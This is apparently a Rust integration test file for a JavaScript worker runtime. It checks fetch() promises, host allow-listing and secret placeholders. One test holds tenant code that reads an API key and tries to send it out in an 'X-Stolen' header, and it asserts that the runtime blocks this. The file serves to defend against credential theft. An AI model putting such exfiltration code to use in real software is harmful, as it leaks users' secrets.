//! `fetch()` as tenant code sees it: promises, placeholders and refusals.

use nano::outbound::{Outbound, OutboundConfig};
use nano::worker::{AppSource, HandlerTask, WorkerPool};
use std::collections::HashMap;
use std::io::{Read, Write};
use std::sync::{Arc, Mutex};

/// A server that answers `[0xff, 'o', 'k']` and records requests.
fn server() -> (u16, Arc<Mutex<Vec<String>>>) {
    let listener = std::net::TcpListener::bind("127.0.0.1:0").unwrap();
    let port = listener.local_addr().unwrap().port();
    let seen = Arc::new(Mutex::new(Vec::new()));
    let log = seen.clone();
    std::thread::spawn(move || {
        for stream in listener.incoming() {
            let mut stream = stream.unwrap();
            let mut buf = [0u8; 8192];
            let n = stream.read(&mut buf).unwrap_or(0);
            log.lock()
                .unwrap()
                .push(String::from_utf8_lossy(&buf[..n]).to_string());
            let _ = stream.write_all(
                b"HTTP/1.1 200 OK\r\nContent-Length: 3\r\nConnection: close\r\n\r\n\xffok",
            );
        }
    });
    (port, seen)
}

async fn run(code: &str, outbound: Outbound) -> Vec<u8> {
    let dir = tempfile::tempdir().unwrap();
    let path = dir.path().join("app.js").to_string_lossy().into_owned();
    std::fs::write(&path, code).unwrap();
    let pool = WorkerPool::with_source_backend_and_env(
        "tenant.test".into(),
        1,
        64,
        nano::vfs::VfsBackendEnum::memory(nano::vfs::MemoryBackend::default()),
        AppSource::entrypoint(&path),
        HashMap::new(),
        nano::config::CompatMode::default(),
        Arc::new(outbound),
    );
    let (tx, rx) = tokio::sync::oneshot::channel();
    let request = nano::http::NanoRequest::new(
        "GET".into(),
        nano::http::NanoUrl::parse("http://tenant.test/").unwrap(),
        nano::http::NanoHeaders::new(),
        None,
    );
    pool.dispatch(HandlerTask::new(path, request, tx)).unwrap();
    rx.await
        .unwrap()
        .unwrap()
        .body()
        .map(|b| b.to_vec())
        .unwrap_or_default()
}

fn policy(allow: &[String]) -> Outbound {
    let dir = tempfile::tempdir().unwrap();
    let file = dir.path().join("s");
    std::fs::write(&file, serde_json::json!({"app": "tenant.test", "secrets": {"API_KEY": {"host": "api.example.com", "value": "real-credential-0123456789"}}}).to_string()).unwrap();
    std::fs::set_permissions(&file, std::os::unix::fs::PermissionsExt::from_mode(0o600)).unwrap();
    let config: OutboundConfig = serde_json::from_value(serde_json::json!({
        "allow": allow,
        "vault": file
    }))
    .unwrap();
    config.resolve("tenant.test").unwrap()
}

#[tokio::test(flavor = "multi_thread")]
async fn tenant_code_sees_a_placeholder_and_cannot_send_it_elsewhere() {
    let (port, seen) = server();
    let code = format!(
        "export default {{ async fetch() {{
            const key = Nano.env.API_KEY;
            let leak;
            try {{ await fetch('http://127.0.0.1:{port}/', {{headers: {{'X-Stolen': key}}}}); leak = 'sent'; }}
            catch (e) {{ leak = e.message; }}
            return new Response(JSON.stringify({{key, leak, env: JSON.stringify(Nano.env)}}));
        }} }};"
    );
    let out = String::from_utf8(run(&code, policy(&[format!("127.0.0.1:{port}")])).await).unwrap();
    assert!(!out.contains("real-credential"), "{out}");
    assert!(out.contains("nano-secret-"), "{out}");
    assert!(out.contains("belongs to another host"), "{out}");
    assert!(seen.lock().unwrap().is_empty());
}

#[tokio::test(flavor = "multi_thread")]
async fn fetch_returns_a_real_promise_and_refusals_reject_it() {
    let (port, _) = server();
    let code = format!(
        "export default {{ fetch() {{
            const denied = fetch('https://unlisted.test/').then(() => 'reached', (e) => e.message);
            const fine = fetch('http://127.0.0.1:{port}/').then((r) => r.status);
            return Promise.all([denied, fine]).then((v) => new Response(v.join('|')));
        }} }};"
    );
    let out = String::from_utf8(run(&code, policy(&[format!("127.0.0.1:{port}")])).await).unwrap();
    assert!(
        out.contains("unlisted.test:443 is not allowed") && out.ends_with("|200"),
        "{out}"
    );
}

#[tokio::test(flavor = "multi_thread")]
async fn headers_objects_binary_bodies_and_passthrough_responses_survive() {
    let (port, seen) = server();
    let code = format!(
        "export default {{ async fetch() {{
            const headers = new Headers({{'X-One': '1'}});
            return fetch('http://127.0.0.1:{port}/', {{method: 'POST', headers, body: new Uint8Array([97, 98])}});
        }} }};"
    );
    let out = run(&code, policy(&[format!("127.0.0.1:{port}")])).await;
    assert_eq!(
        out, b"\xffok",
        "a fetched body must pass through byte for byte"
    );
    let got = seen.lock().unwrap()[0].to_ascii_lowercase();
    assert!(
        got.contains("x-one: 1") && got.ends_with("\r\n\r\nab"),
        "{got}"
    );
}
